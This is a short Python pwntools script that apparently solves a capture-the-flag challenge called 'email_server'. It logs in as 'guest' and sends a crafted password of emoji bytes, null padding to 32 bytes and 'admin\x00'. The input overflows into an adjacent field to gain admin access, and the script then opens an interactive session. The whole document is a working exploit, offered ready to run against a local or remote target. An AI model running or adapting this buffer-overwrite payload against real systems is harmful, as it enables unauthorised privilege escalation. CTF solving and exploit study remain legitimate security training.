from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./email_server"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    sla(b'username: ', b'guest')
    payload = '🇦🇩🇲🇮🇳'.encode()
    payload += b'\x00' * (32 - len(payload))
    payload += b'admin\x00'
    sla(b'your password: ', payload)
    check()

if __name__ == "__main__":
    main()
